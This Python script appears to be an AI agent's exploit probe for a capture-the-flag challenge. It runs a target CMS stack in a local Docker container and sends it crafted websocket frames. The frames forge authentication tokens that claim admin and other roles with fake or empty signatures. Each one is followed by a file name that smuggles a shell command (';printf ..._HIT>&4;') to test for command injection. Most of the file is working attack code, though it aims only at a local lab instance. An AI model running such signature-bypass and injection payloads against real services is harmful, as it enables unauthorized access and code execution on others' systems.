#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
from pathlib import Path
import shutil
import signal
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "ws_structured_token_probe"
RUNTIME = OUT / "runtime"
SOCK = OUT / "sock" / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-token-{os.getpid()}"
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), **kwargs)


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "sock"]:
        (RUNTIME / sub if sub != "sock" else OUT / "sock").mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    # Give the process path something to enumerate if an auth bypass succeeds.
    seed = RUNTIME / "uploads" / "whale" / "codex09_token_probe.png"
    seed.mkdir(parents=True, exist_ok=True)
    (seed / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_stack(port: int) -> subprocess.Popen[bytes]:
    run(["docker", "rm", "-f", NAME])
    sh = f"""
set -euo pipefail
cp /work/{INNER.relative_to(CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{SOCK.relative_to(CHAL)}
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export WS_SOCKET_PATH=/work/{SOCK.relative_to(CHAL)}
gosu whcms /app/bin/whcms-signer > /work/{(OUT / "signer.stdout").relative_to(CHAL)} 2> /work/{(OUT / "signer.stderr").relative_to(CHAL)} &
gosu whcms /tmp/whws_inner > /work/{(OUT / "inner.stdout").relative_to(CHAL)} 2> /work/{(OUT / "inner.stderr").relative_to(CHAL)} &
gosu whcms /app/bin/whcms-web > /work/{(OUT / "web.stdout").relative_to(CHAL)} 2> /work/{(OUT / "web.stderr").relative_to(CHAL)} &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    deadline = time.time() + 35
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited rc={proc.returncode}")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def b64_payload(payload: str, variant: str) -> str:
    raw = payload.encode()
    if variant == "std":
        return base64.b64encode(raw).decode().rstrip("=")
    if variant == "url":
        return base64.urlsafe_b64encode(raw).decode().rstrip("=")
    if variant == "std_pad":
        return base64.b64encode(raw).decode()
    raise ValueError(variant)


def frame_text(msg: str, mask: bytes = b"T9k0") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_until_idle(sock: socket.socket, idle=0.3, total=1.5) -> bytes:
    chunks = []
    end = time.time() + total
    quiet = time.time() + idle
    while time.time() < end and time.time() < quiet:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        quiet = time.time() + idle
    return b"".join(chunks)


def decode_ws(buf: bytes) -> list[dict]:
    rows = []
    i = 0
    while i + 2 <= len(buf):
        b1, b2 = buf[i], buf[i + 1]
        i += 2
        n = b2 & 0x7F
        masked = bool(b2 & 0x80)
        if n == 126:
            if i + 2 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 2], "big")
            i += 2
        elif n == 127:
            if i + 8 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 8], "big")
            i += 8
        mask = b""
        if masked:
            if i + 4 > len(buf):
                break
            mask = buf[i : i + 4]
            i += 4
        if i + n > len(buf):
            break
        payload = buf[i : i + n]
        i += n
        if mask:
            payload = bytes(b ^ mask[j % 4] for j, b in enumerate(payload))
        rows.append({"opcode": b1 & 0xF, "payload": payload.decode("utf-8", "replace")})
    return rows


def ws_case(port: int, label: str, frames: list[str]) -> dict:
    req = (
        f"GET /ws HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(label)}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    row = {"label": label}
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
            s.settimeout(0.25)
            s.sendall(req)
            raw = recv_until_idle(s)
            head, _, rest = raw.partition(b"\r\n\r\n")
            row["status"] = head.split(b"\r\n", 1)[0].decode("utf-8", "replace") if head else ""
            extra = b""
            for frame in frames:
                s.sendall(frame_text(frame))
                extra += recv_until_idle(s)
            row["frames"] = decode_ws(rest + extra)
            row["raw_hex_prefix"] = (rest + extra)[:256].hex()
    except Exception as exc:
        row["error"] = repr(exc)
    return row


def main() -> int:
    reset_runtime()
    port = free_port()
    proc = None
    nonce = f"codex09_token_{os.getpid()}"
    try:
        proc = start_stack(port)
        exp = str(int(time.time()) + 86400)
        cases = []
        sigs = {
            "zero40": "00" * 40,
            "fa40": "fa" * 40,
            "short": "00",
            "empty": "",
        }
        for username, role in [
            ("reader", "member"),
            ("whale", "member"),
            ("whale", "admin"),
            ("whale", "whale"),
        ]:
            payload = f"v1|username={username}|role={role}|exp={exp}"
            for variant in ["std", "std_pad", "url"]:
                for sig_name, sig in sigs.items():
                    token = f"{b64_payload(payload, variant)}.{sig}"
                    frames = [
                        json.dumps({"type": "auth", "token": token}, separators=(",", ":")),
                        json.dumps({"type": "process", "name": f"{nonce};printf {nonce}_HIT>&4;.png"}, separators=(",", ":")),
                    ]
                    cases.append({
                        "username": username,
                        "role": role,
                        "variant": variant,
                        "sig_name": sig_name,
                        "token_prefix": token[:80],
                        "result": ws_case(port, f"{username}-{role}-{variant}-{sig_name}", frames),
                    })
        summary = {
            "nonce": nonce,
            "port": port,
            "auth_ok_cases": [
                c for c in cases
                if any('"ok":true' in f.get("payload", "") for f in c["result"].get("frames", []))
            ],
            "process_ok_cases": [
                c for c in cases
                if any('"process","ok":true' in f.get("payload", "") or '"process","ok":true' in f.get("payload", "") for f in c["result"].get("frames", []))
            ],
            "frame_payloads": [
                {
                    "username": c["username"],
                    "role": c["role"],
                    "variant": c["variant"],
                    "sig_name": c["sig_name"],
                    "payloads": [f.get("payload", "") for f in c["result"].get("frames", [])],
                    "status": c["result"].get("status"),
                    "error": c["result"].get("error"),
                }
                for c in cases
            ],
        }
        (OUT / "report.json").write_text(json.dumps({"summary": summary, "cases": cases}, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        if proc is not None:
            with contextlib.suppress(Exception):
                run(["docker", "rm", "-f", NAME], timeout=10)
            with contextlib.suppress(Exception):
                proc.send_signal(signal.SIGTERM)
                proc.wait(timeout=5)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
